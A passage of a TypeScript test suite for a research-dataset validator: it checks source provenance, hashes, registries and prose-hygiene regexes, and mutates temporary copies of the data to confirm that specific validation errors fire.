    const requiredStepPrefixes = Array.from({ length: 10 }, (_, idx) => `src-p10${String(idx + 1).padStart(2, '0')}-`)
    for (const prefix of requiredStepPrefixes) {
      expect(p10Milestones.some((m) => String(m.source_id).startsWith(prefix))).toBe(true)
    }

    const popMythRe =
      /\btriune brain\b|\breptilian brain\b|\blizard brain\b|\bdopamine detox\b|\bdopamine hit\b|\bchemical imbalance\b|\bcuddle hormone\b|\blove hormone\b|\bpleasure molecule\b|\bhappy hormone\b|\balpha male\b|left[- ]brain\s*\/\s*right[- ]brain|\b10%\s+of\s+the\s+brain\b|\bphrenology\b/i
    const goldwaterRe = /\bnarcissist(?:ic|ism)?\b|\bsociopath(?:ic|y)?\b|\bpsychopath(?:ic|y)?\b|\bbipolar\b/i
    const adviceRe = /\binvestment advice\b|\bstrong buy\b|\bprice target\b/i
    const localUriRe = /file:\/\//i
    const hasDisallowedCtrlChar = (text: string): boolean => {
      for (let i = 0; i < text.length; i += 1) {
        const code = text.charCodeAt(i)
        if ((code >= 0x00 && code <= 0x08) || code === 0x0b || code === 0x0c || (code >= 0x0e && code <= 0x1f)) {
          return true
        }
      }
      return false
    }

    const figureIds = readYamlIds('data/people/figures.yaml')
    const platformIds = readYamlIds('data/robotics/platforms.yaml')
    const embodiedIds = new Set(readJsonl('data/robotics/embodied-models.jsonl').map((r) => String(r.id)))
    const longWaveIds = readYamlIds('data/history/long-waves.yaml')
    const brainIds = readYamlIds('data/cognition/brain-subsystems.yaml')
    const loopIds = readYamlIds('data/evolutionary-dynamics/neuromodulatory-loops.yaml')
    const caseIds = new Set(
      readJsonl('data/evolutionary-dynamics/niche-construction-equilibria.jsonl').map((r) => String(r.case_id))
    )

    const referencedOrgs = new Set<string>()
    for (const m of p10Milestones) {
      const sid = String(m.source_id)
      const src = sourceById.get(sid)
      expect(src).toBeDefined()
      expect(typeof src?.content_sha256 === 'string' && /^[a-f0-9]{64}$/.test(src.content_sha256)).toBe(true)
      expect(['structured_digest_only', 'full_markdown_snapshot'].includes(String(src?.storage_mode))).toBe(true)
      expect(typeof src?.local_path === 'string' && src.local_path.length > 0).toBe(true)
      expect(existsSync(join(REPO_ROOT, String(src?.local_path)))).toBe(true)

      const prose = `${String(m.title ?? '')}\n${String(m.summary ?? '')}`
      expect(prose.includes('\uFFFD')).toBe(false)
      expect(hasDisallowedCtrlChar(prose)).toBe(false)
      expect(localUriRe.test(prose)).toBe(false)
      expect(popMythRe.test(prose)).toBe(false)
      expect(goldwaterRe.test(prose)).toBe(false)
      expect(adviceRe.test(prose)).toBe(false)

      const linked = Array.isArray(m.linked_entity_ids) ? (m.linked_entity_ids as string[]) : []
      expect(linked.length).toBeGreaterThanOrEqual(1)
      for (const eid of linked) {
        expect(figureIds.has(eid)).toBe(false)
        expect(platformIds.has(eid)).toBe(false)
        expect(embodiedIds.has(eid)).toBe(false)
        expect(RING2B_SPOF_NODE_IDS.has(eid)).toBe(false)
        expect(longWaveIds.has(eid)).toBe(false)
        expect(brainIds.has(eid)).toBe(false)
        expect(loopIds.has(eid)).toBe(false)
        expect(caseIds.has(eid)).toBe(false)
        referencedOrgs.add(eid)
      }
    }

    const policyEvents = readJsonl('data/macro/policy-social-events.jsonl')
    for (const ev of policyEvents) {
      if (ev.category !== 'digital_ownership_consumer_law') continue
      const orgs = Array.isArray(ev.linked_org_ids) ? (ev.linked_org_ids as string[]) : []
      for (const oid of orgs) {
        expect(oid.startsWith('other-')).toBe(false)
        referencedOrgs.add(oid)
      }
    }

    const orgIds = readYamlIds('data/registries/orgs.yaml')
    expect(orgIds.size).toBeGreaterThanOrEqual(569)
    const wave1Orgs = [
      'uk-parliament',
      'us-courts-ca2',
      'us-courts-ca9',
      'us-copyright-office',
      'cjeu',
      'accc',
      'french-cour-de-cassation',
      'uk-cma',
      'internet-archive',
      'software-heritage'
    ]
    for (const oid of wave1Orgs) {
      expect(orgIds.has(oid)).toBe(true)
      expect(referencedOrgs.has(oid)).toBe(true)
    }
  })

  test('Pass 4cc (Phase 10 W4): negative tests lock all 5 consolidated Wave 1-4 Ring 2C guards', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p10w4-p4cc-'))
    try {
      copyRepoToTmp(tmp)

      // Guard 1: drop software-heritage, inject other-government on a Ring 2C policy event, bleed key_figures into Ring 2C milestone
      const orgsPath = join(tmp, 'data', 'registries', 'orgs.yaml')
      writeFileSync(
        orgsPath,
        readFileSync(orgsPath, 'utf-8').replace(/^- id: software-heritage\n(?: {2}.*\n)+/m, ''),
        'utf-8'
      )

      const psePath = join(tmp, 'data', 'macro', 'policy-social-events.jsonl')
      let pseMutated = false
      const pseRows = readFileSync(psePath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (!pseMutated && r.category === 'digital_ownership_consumer_law') {
            pseMutated = true
            return { ...r, linked_org_ids: ['other-government'] }
          }
          return r
        })
      writeFileSync(psePath, `${pseRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const msPath = join(tmp, 'data', 'observations', 'milestones.jsonl')
      let msMutated = false
      const msRows = readFileSync(msPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (!msMutated && typeof r.source_id === 'string' && r.source_id.startsWith('src-p10')) {
            msMutated = true
            return { ...r, linked_entity_ids: ['sam-altman'] }
          }
          return r
        })
      writeFileSync(msPath, `${msRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Guard 2: strip a {#product_id} anchor, drop phase10-coverage-inventory.md link, inject stale Post-Wave 1–3
      const firstProductId =
        (
          JSON.parse(
            readFileSync(join(tmp, 'data', 'software', 'product-cohort.jsonl'), 'utf-8')
              .split('\n')
              .find((l) => l.trim().length > 0) ?? '{}'
          ) as { product_id?: string }
        ).product_id ?? ''
      const catPath = join(tmp, 'content', 'software', 'product-cohort-and-ownership-events-catalog.md')
      writeFileSync(catPath, readFileSync(catPath, 'utf-8').replaceAll(`{#${firstProductId}}`, ''), 'utf-8')

      const swReadmePath = join(tmp, 'content', 'software', 'README.md')
      writeFileSync(
        swReadmePath,
        `${readFileSync(swReadmePath, 'utf-8').replaceAll('../audits/phase10-coverage-inventory.md', './missing.md')}\n\nPost-Wave 1–3\n`,
        'utf-8'
      )

      // Guard 3: downgrade mech-marginal, prematurely flip mech-digital-ownership, bleed src-p1001-* onto blk/capex-depreciation-patience
      const mechPath = join(tmp, 'data', 'synthesis', 'mechanisms.yaml')
      writeFileSync(
        mechPath,
        readFileSync(mechPath, 'utf-8')
          .replace(
            /(- id: mech-marginal-code-collapse-saas-oversupply-loop[\s\S]*?empirical_status:\s*)partially_observed/,
            '$1structural_hypothesis'
          )
          .replace(
            /(- id: mech-digital-ownership-erosion-sovereign-software-backlash[\s\S]*?empirical_status:\s*)partially_observed/,
            '$1empirically_observed'
          ),
        'utf-8'
      )
      writeFileSync(join(tmp, 'data', 'software', 'post-ai-archetypes.yaml'), '[]\n', 'utf-8')
      const blkPath = join(tmp, 'data', 'registries', 'blockers.yaml')
      writeFileSync(
        blkPath,
        readFileSync(blkPath, 'utf-8').replace(
          /(id: blk\/capex-depreciation-patience[\s\S]*?source_ids:\n)/,
          '$1    - src-p1001-ia-software-all\n'
        ),
        'utf-8'
      )

      // Guard 4 & 5: synthetic JSON SHA + /PRESS/ + metadata_only on src-p1001-*, valkey license regression, null SHA, null citation on src-p1009-oa-*
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      let p1001Mutated = 0
      let p1009Mutated = false
      const srcRows = readFileSync(srcPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (r.source_id === 'src-p1005-valkey-lf-press') {
            return { ...r, license_spdx: 'BSD-3-Clause' }
          }
          if (typeof r.source_id === 'string' && r.source_id.startsWith('src-p1001-')) {
            if (p1001Mutated === 0) {
              p1001Mutated += 1
              const nextUrl = 'https://example.org/PRESS/'
              const syntheticHash = createHash('sha256')
                .update(
                  JSON.stringify({
                    canonical_url: nextUrl,
                    source_kind: r.source_kind,
                    title: r.title,
                    authors_or_org: r.authors_or_org,
                    published_at: r.published_at
                  })
                )
                .digest('hex')
              return { ...r, canonical_url: nextUrl, content_sha256: syntheticHash, storage_mode: 'metadata_only' }
            }
            if (p1001Mutated === 1) {
              p1001Mutated += 1
              return { ...r, content_sha256: null }
            }
          }
          if (
            !p1009Mutated &&
            typeof r.source_id === 'string' &&
            r.source_id.startsWith('src-p1009-oa-') &&
            r.source_kind === 'paper'
          ) {
            p1009Mutated = true
            return { ...r, citation_count: null }
          }
          return r
        })
      writeFileSync(srcPath, `${srcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4cc Wave 1 steward org violation: missing org "software-heritage"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cc Wave 1 placeholder org violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cc Wave 1 milestones isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(`Pass 4cc Wave 3 catalog anchor violation: missing "{#${firstProductId}}"`)
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4cc Wave 3 index parity violation: README missing phase10-coverage-inventory.md link'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cc Wave 4 index banner violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4cc Wave 3 mechanism violation') &&
            e.message.includes('mech-marginal-code-collapse-saas-oversupply-loop')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4cc Wave 3 mechanism violation') &&
            e.message.includes('mech-digital-ownership-erosion-sovereign-software-backlash')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cc Wave 3 blocker isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4cc Phase 10 provenance violation: bare-root canonical_url "https://example.org/PRESS/"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4cc Phase 10 provenance violation: storage_mode="metadata_only"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4cc Phase 10 zero-synthetic-JSON-SHA guard violation'))
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4cc Phase 10 license regression on "src-p1005-valkey-lf-press"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cc Phase 10 zero-null SHA violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cc Phase 10 OpenAlex citation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 10 Wave 4: CITATION.cff matches Croissant 0.10.0-phase10, active doc headers carry zero superseded Phase 9 counts, ATTRIBUTION.md clears stale W2 notes, and software README links inventory', () => {
    const cff = readFileSync(join(REPO_ROOT, 'CITATION.cff'), 'utf-8')
    const versionMatch = cff.match(/^version:\s*"([^"]+)"/m)
    expect(versionMatch).not.toBeNull()
    const cffVersion = versionMatch?.[1] ?? ''
    expect(cffVersion).toBe(buildCroissantMetadata([]).version)

    const stalePhase9Tokens = [
      '83,281',
      '61/67',
      '61 / 67',
      '2,932',
      '2,931',
      '`76` SQL views / `77` JSON exports',
      '`131` repo-wide'
    ]
    const activeHeaderDocs = [
      'README.md',
      'SPEC.md',
      'content/models/README.md',
      'content/macro/README.md',
      'content/macro/supply-chain-country-geography.md',
      'content/robotics/README.md',
      'content/robotics/comparative-labor-and-robot-density.md',
      'content/people/README.md',
      'content/cognition/README.md',
      'content/cognition/brain-subsystems-and-bci-catalog.md',
      'content/evolutionary-dynamics/README.md',
      'content/evolutionary-dynamics/neuromodulatory-loops-and-equilibria-catalog.md',
      'content/software/README.md'
    ]
    for (const relPath of activeHeaderDocs) {
      const header = readFileSync(join(REPO_ROOT, relPath), 'utf-8').split('\n').slice(0, 12).join('\n')
      for (const tok of stalePhase9Tokens) {
        expect(header.includes(tok), `${relPath} header contains stale Phase 9 token "${tok}"`).toBe(false)
      }
      if (!relPath.startsWith('content/evolutionary-dynamics/')) {
        expect(header.includes('0.9.0-phase9'), `${relPath} header contains stale 0.9.0-phase9`).toBe(false)
      }
    }

    const evolReadme = readFileSync(join(REPO_ROOT, 'content/evolutionary-dynamics/README.md'), 'utf-8')
    expect(evolReadme).toContain(`live repo \`${buildCroissantMetadata([]).version}\``)

    const attrib = readFileSync(join(REPO_ROOT, 'ATTRIBUTION.md'), 'utf-8')
    expect(attrib.includes('pending Wave 2 `phase10-cards.ts` digests')).toBe(false)
    expect(attrib).toContain('Phase 10 Provenance Consolidation')
    expect(attrib.includes('metadata_only')).toBe(false)

    const swReadme = readFileSync(join(REPO_ROOT, 'content/software/README.md'), 'utf-8')
    expect(swReadme.includes('Post-Wave 1–3')).toBe(false)
    expect(swReadme).toContain('../audits/phase10-coverage-inventory.md')
  })

  test('Phase 10 Red-Team R1 (D1–D3): all 10 remediated primary/Wayback caches pass content-authenticity guards with zero wrong-act/redirect markers', () => {
    const srcRows = readFileSync(join(REPO_ROOT, 'data/observations/sources.jsonl'), 'utf-8')
      .trimEnd()
      .split('\n')
      .map((l) => JSON.parse(l) as { source_id: string; canonical_url: string; content_sha256: string | null })
    expect(srcRows.length).toBeGreaterThanOrEqual(3583)
    expect(computePhase10SourceIds(REPO_ROOT).size).toBe(651)
    expect(srcRows.some((r) => r.source_id === 'src-p1007-eu-skg-decision-2024-1824')).toBe(true)
    expect(srcRows.some((r) => r.source_id === 'src-p1007-eu-skg-decision-2024-1792')).toBe(false)

    const urlCounts = new Map<string, number>()
    for (const r of srcRows) urlCounts.set(r.canonical_url, (urlCounts.get(r.canonical_url) ?? 0) + 1)
    const dupUrls = Array.from(urlCounts.values()).filter((c) => c > 1).length
    expect(dupUrls).toBe(4)

    const rawRoot = join(REPO_ROOT, '.cache/raw')
    if (!existsSync(rawRoot)) return

    const byId = new Map(srcRows.map((r) => [r.source_id, r]))
    const checks: readonly {
      readonly id: string
      readonly provider: string
      readonly required: readonly string[]
      readonly forbidden: readonly string[]
    }[] = [
      {
        id: 'src-p1007-eu-skg-decision-2024-1824',
        provider: 'software-ownership-revocation-sources',
        required: ['Stop Destroying Videogames', '2024/1824'],
        forbidden: ['Committee of the Regions']
      },
      {
        id: 'src-p1003-apple-aperture-eol',
        provider: 'vendor-docs-cohort',
        required: ['Aperture', 'Photos', 'macOS Catalina'],
        forbidden: ['error 9', '4013']
      },
      {
        id: 'src-p1003-adobe-cc-2013-news',
        provider: 'wayback-cohort',
        required: ['Creative Cloud', 'CS6', 'May 6, 2013'],
        forbidden: ['<title>Adobe Newsroom</title>']
      },
      {
        id: 'src-p1003-sketchup-classic-end-2020',
        provider: 'wayback-cohort',
        required: ['November 4, 2020', 'Classic', 'perpetual', 'subscription'],
        forbidden: ['https://sketchup.trimble.com/en/blog"']
      },
      {
        id: 'src-p1004-intuit-mint-eol-2024',
        provider: 'wayback-cohort',
        required: ['Minters', 'Credit Karma', 'Mint'],
        forbidden: ['https://www.creditkarma.com/cash-flow']
      },
      {
        id: 'src-p1004-whatsapp-free-2016',
        provider: 'wayback-cohort',
        required: ['no longer charge', 'subscription', 'WhatsApp'],
        forbidden: ['<link rel="canonical" href="https://blog.whatsapp.com"']
      },
      {
        id: 'src-p1004-olive-ai-wb-2023',
        provider: 'vendor-docs-cohort',
        required: ['Olive', 'Waystar', 'Humata'],
        forbidden: ['https://www.waystar.com/"']
      },
      {
        id: 'src-p1005-wb-multiversus',
        provider: 'wayback-cohort',
        required: ['Season 5', 'May 30', 'offline', 'MultiVersus'],
        forbidden: ['<title>Warner Bros. Games</title>']
      },
      {
        id: 'src-p1005-docker-sub-2021',
        provider: 'wayback-cohort',
        required: ['250 employees', '10 million', 'Docker Desktop'],
        forbidden: ['november-2024-updated-plans-announcement']
      },
      {
        id: 'src-p1006-37signals-once-blog-2023',
        provider: 'wayback-cohort',
        required: ['ONCE', '37signals', 'Jason Fried', 'subscription'],
        forbidden: ['https://www.hey.com/world/']
      }
    ]

    for (const c of checks) {
      const row = byId.get(c.id)
      expect(row, `missing source ${c.id}`).toBeDefined()
      if (!row?.content_sha256) continue
      const urlHash8 = createHash('sha256').update(row.canonical_url).digest('hex').slice(0, 8)
      const providerDir = join(rawRoot, c.provider)
      const dateDirs = readdirSync(providerDir)
        .filter((d) => /^\d{4}-\d{2}-\d{2}$/.test(d))
        .sort((a, b) => b.localeCompare(a))
      let payloadPath: string | null = null
      for (const d of dateDirs) {
        const dirPath = join(providerDir, d)
        const metaName = readdirSync(dirPath).find((n) => n.endsWith(`-${urlHash8}.meta.json`))
        if (!metaName) continue
        const meta = JSON.parse(readFileSync(join(dirPath, metaName), 'utf-8')) as {
          url: string
          file_path: string
        }
        if (meta.url === row.canonical_url) {
          payloadPath = join(REPO_ROOT, meta.file_path)
          break
        }
      }
      expect(payloadPath, `missing cached payload for ${c.id}`).not.toBeNull()
      if (!payloadPath) continue
      const buf = readFileSync(payloadPath)
      const diskSha = createHash('sha256').update(buf).digest('hex')
      expect(diskSha, `SHA mismatch for ${c.id}`).toBe(row.content_sha256)
      const lower = buf.toString('utf-8').toLowerCase()
      for (const req of c.required) {
        expect(lower.includes(req.toLowerCase()), `${c.id} missing required "${req}"`).toBe(true)
      }
      for (const forbid of c.forbidden) {
        expect(lower.includes(forbid.toLowerCase()), `${c.id} matched forbidden "${forbid}"`).toBe(false)
      }
    }
  })

  test('Phase 10 Red-Team R2 (D2): Pass 4bs–4cc reject all 8 validator-vs-inventory bypass mutant classes', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p10r2-d2-'))
    try {
      copyRepoToTmp(tmp)

      // 1 & 2: Pass 4bs (src-p1001-*) and Pass 4bt (src-p1002-*) reserved Phase 11 registries + local file:// URIs
      const supplyPath = join(tmp, 'data', 'software', 'supply-series.jsonl')
      let p1001SupplyDone = 0
      let p1002SupplyDone = 0
      const supplyRows = readFileSync(supplyPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          const sid = typeof r.source_id === 'string' ? r.source_id : ''
          if (sid.startsWith('src-p1001-') && p1001SupplyDone === 0) {
            p1001SupplyDone += 1
            return {
              ...r,
              registry_source: 'product_hunt',
              sampling_frame_notes: `${String(r.sampling_frame_notes ?? '')} file:///Users/dev/notes.txt`
            }
          }
          if (sid.startsWith('src-p1002-') && p1002SupplyDone === 0) {
            p1002SupplyDone += 1
            return {
              ...r,
              registry_source: 'yc_directory',
              left_truncation_caveat: `${String(r.left_truncation_caveat ?? '')} file:///home/dev/caveat.txt`
            }
          }
          return r
        })
      writeFileSync(supplyPath, `${supplyRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // 3, 4, 5, 6: Pass 4bu (desktop), 4bv (b2b_web_saas), 4bw (games_drm_storefronts)
      // - one-sided pricing_shift_year (no summary) & pricing_shift_summary (no year)
      // - active with non-null failure_mechanism
      // - <40-char pricing_shift_summary when pricing_shift_year is set (4bu)
      // - local file:/// URI in business_category / failure_mechanism / pricing_shift_summary
      const cohortPath = join(tmp, 'data', 'software', 'product-cohort.jsonl')
      const seenActive = new Set<string>()
      const seenNoYr = new Set<string>()
      const seenNoSum = new Set<string>()
      const seenShortOrUri = new Set<string>()
      const cohortRows = readFileSync(cohortPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          const seg = String(r.segment ?? '')
          if (seg !== 'desktop_creative_os_devtools' && seg !== 'b2b_web_saas' && seg !== 'games_drm_storefronts') {
            return r
          }
          if (r.lifecycle_status === 'active' && !seenActive.has(seg)) {
            seenActive.add(seg)
            return {
              ...r,
              failure_mechanism: 'Unexpected non-null failure mechanism on an active row file:///home/dev/leak.md'
            }
          }
          if (r.pricing_shift_year === null && r.pricing_shift_summary === null && !seenNoYr.has(seg)) {
            seenNoYr.add(seg)
            return {
              ...r,
              pricing_shift_summary:
                'One-sided pricing shift summary without shift year present file:///Users/dev/shift.md'
            }
          }
          if (r.pricing_shift_year !== null && !seenNoSum.has(seg)) {
            seenNoSum.add(seg)
            return {
              ...r,
              pricing_shift_summary: null
            }
          }
          if (r.pricing_shift_year !== null && !seenShortOrUri.has(seg)) {
            seenShortOrUri.add(seg)
            return {
              ...r,
              business_category: `${String(r.business_category ?? '')} file:///home/dev/cat.md`,
              pricing_shift_summary: 'Too short summary'
            }
          }
          return r
        })
      writeFileSync(cohortPath, `${cohortRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // 7: Pass 4by (digital_ownership_consumer_law) non-null physical/geo col, <80-char summary, local file:/// URI
      const psePath = join(tmp, 'data', 'macro', 'policy-social-events.jsonl')
      let pseMutated = 0
      const pseRows = readFileSync(psePath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (r.category === 'digital_ownership_consumer_law' && pseMutated === 0) {
            pseMutated += 1
            return {
              ...r,
              hazard_class: 'seismic_tsunami',
              summary: 'Short file:///Users/dev/doc.pdf'
            }
          }
          return r
        })
      writeFileSync(psePath, `${pseRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // 8: Pass 4cc All-Rights-Reserved-Metadata-Only downgrade & PHASE10_LICENSE_OVERRIDES regression
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (r.source_id === 'src-p1001-wd-q7397-software') {
            return { ...r, license_spdx: 'All-Rights-Reserved-Metadata-Only' }
          }
          if (r.source_id === 'src-p1005-veracrypt-github') {
            return { ...r, license_spdx: 'MIT' }
          }
          return r
        })
      writeFileSync(srcPath, `${srcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      const hasMsg = (needle: string): boolean => rep.errors.some((e) => e.message.includes(needle))

      expect(hasMsg('Pass 4bs Phase 11 reservation violation')).toBe(true)
      expect(hasMsg('Pass 4bs portability violation')).toBe(true)
      expect(hasMsg('Pass 4bt Phase 11 reservation violation')).toBe(true)
      expect(hasMsg('Pass 4bt portability violation')).toBe(true)

      for (const passLabel of ['Pass 4bu', 'Pass 4bv', 'Pass 4bw'] as const) {
        expect(hasMsg(`${passLabel} pricing shift violation`), `${passLabel} shift`).toBe(true)
        expect(hasMsg('without pricing_shift_year'), `${passLabel} one-sided summary`).toBe(true)
        expect(hasMsg(`${passLabel} exit integrity violation`), `${passLabel} active fail mech`).toBe(true)
        expect(hasMsg(`${passLabel} portability violation`), `${passLabel} local URI`).toBe(true)
      }
      expect(
        rep.errors.filter((e) => e.message.includes('sets pricing_shift_summary without pricing_shift_year')).length
      ).toBe(3)
      expect(rep.errors.filter((e) => e.message.includes('(active) must keep failure_mechanism null')).length).toBe(3)
      expect(
        rep.errors.filter((e) =>
          e.message.includes('requires pricing_shift_summary >= 40 chars when pricing_shift_year is set')
        ).length
      ).toBeGreaterThanOrEqual(3)

      expect(hasMsg('Pass 4by physical/geo column violation')).toBe(true)
      expect(hasMsg('Pass 4by summary length violation')).toBe(true)
      expect(hasMsg('Pass 4by portability violation')).toBe(true)

      expect(hasMsg('Pass 4cc Phase 10 license downgrade violation on "src-p1001-wd-q7397-software"')).toBe(true)
      expect(hasMsg('Pass 4cc Phase 10 license regression on "src-p1005-veracrypt-github"')).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('P11.01 Pass 4cd rejects corrupted Rule-of-40, leaked NDR, duplicate tuple, unreferenced/bare-root source, advice phrase & local file:// URI', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p1101-4cd-'))
    try {
      copyRepoToTmp(tmp)

      const panelPath = join(tmp, 'data', 'software', 'saas-market-panel.jsonl')
      const panelLines = readFileSync(panelPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)

      const adviceToken = ['buy', 'rating'].join(' ')
      const dupSourceRow = {
        ...(panelLines[0] as Record<string, unknown>),
        snapshot_id: 'saas-sec-adobe-2019-dup-test'
      }
      const mutatedPanel = panelLines.map((r, idx) => {
        if (idx === 0) {
          return {
            ...r,
            rule_of_40_pct: typeof r.rule_of_40_pct === 'number' ? r.rule_of_40_pct + 5 : 99.9,
            net_dollar_retention_pct: 120,
            ai_pricing_shift_notes: `Corrupted test row with ${adviceToken} and file:///Users/dev/local.md`
          }
        }
        return r
      })
      mutatedPanel.push(dupSourceRow)
      writeFileSync(panelPath, `${mutatedPanel.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      srcRows.push(
        {
          source_id: 'src-p1101-sec-cf-orphan-test',
          source_kind: 'dataset',
          title: 'Orphan Bare-Root P11.01 Source Test',
          authors_or_org: 'U.S. Securities and Exchange Commission',
          published_at: '2026-12-30',
          captured_at: '2026-12-30T00:00:00.000Z',
          canonical_url: 'https://example.org/',
          wayback_url: null,
          license_spdx: 'Public-Domain',
          storage_mode: 'metadata_only',
          content_sha256: 'ab'.repeat(32),
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        },
        {
          source_id: 'src-p1101-sec-wrong-dir-test',
          source_kind: 'sec_filing',
          title: 'Wrong Directory Digest P11.01 Source Test',
          authors_or_org: 'U.S. Securities and Exchange Commission',
          published_at: '2026-12-30',
          captured_at: '2026-12-30T00:00:00.000Z',
          canonical_url: 'https://www.sec.gov/Archives/edgar/data/1/wrong-dir-test.htm',
          wayback_url: null,
          license_spdx: 'Public-Domain',
          storage_mode: 'structured_digest_only',
          content_sha256: 'cd'.repeat(32),
          local_path: 'content/sources/open-cards/wrong-dir-test.md',
          citation_count: null,
          citation_velocity_per_yr: null
        },
        {
          source_id: 'src-p1101-sec-nonperm-snap-test',
          source_kind: 'sec_filing',
          title: 'Non-Permissive Snapshot P11.01 Source Test',
          authors_or_org: 'U.S. Securities and Exchange Commission',
          published_at: '2026-12-30',
          captured_at: '2026-12-30T00:00:00.000Z',
          canonical_url: 'https://www.sec.gov/Archives/edgar/data/1/nonperm-snap-test.htm',
          wayback_url: null,
          license_spdx: 'All-Rights-Reserved',
          storage_mode: 'full_markdown_snapshot',
          content_sha256: 'ef'.repeat(32),
          local_path: 'content/sources/open-cards/nonperm-snap-test.md',
          citation_count: null,
          citation_velocity_per_yr: null
        }
      )
      writeFileSync(srcPath, `${srcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      const hasMsg = (needle: string): boolean => rep.errors.some((e) => e.message.includes(needle))
      expect(hasMsg('Pass 4cd P11.01 Rule-of-40')).toBe(true)
      expect(hasMsg('Pass 4cd P11.01 P11.02-separation violation')).toBe(true)
      expect(hasMsg('Pass 4cd P11.01 tuple uniqueness violation')).toBe(true)
      expect(hasMsg('Pass 4cd P11.01 prose/advice hygiene violation')).toBe(true)
      expect(hasMsg('Pass 4cd P11.01 provenance violation: bare-root canonical_url')).toBe(true)
      expect(hasMsg('Pass 4cd P11.01 unreferenced source violation: "src-p1101-sec-cf-orphan-test"')).toBe(true)
      expect(
        hasMsg(
          'Pass 4cd P11.01 storage_mode violation: "src-p1101-sec-cf-orphan-test" has disallowed mode="metadata_only"'
        )
      ).toBe(true)
      expect(
        hasMsg(
          'Pass 4cd P11.01 storage_mode violation: "src-p1101-sec-wrong-dir-test" has disallowed mode="structured_digest_only"'
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'sources' &&
            e.message.includes(
              'storage_mode "full_markdown_snapshot" requires a permissive SPDX license; got "All-Rights-Reserved"'
            )
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('P11.02 Pass 4ce rejects missing ev_multiple_basis, fabricated NDR on retired_from_10k, invalid period_kind, bare-root/WAF-403 source, advice phrase & local file:// URI', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p1102-4ce-'))
    try {
      copyRepoToTmp(tmp)

      const panelPath = join(tmp, 'data', 'software', 'saas-market-panel.jsonl')
      const panelLines = readFileSync(panelPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)

      const adviceToken = ['price', 'target'].join(' ')
      panelLines.push({
        snapshot_id: 'saas-bench-bad-method-test',
        org_id: null,
        ticker_or_cohort: 'BAD-COHORT',
        period: '2026-12',
        period_kind: 'annual',
        filing_type: '10-K',
        period_end_date: '2026-12-30',
        era_class: 'ai_era',
        segment: 'b2b_web_saas',
        revenue_usd_m: null,
        yoy_growth_pct: null,
        gross_margin_pct: null,
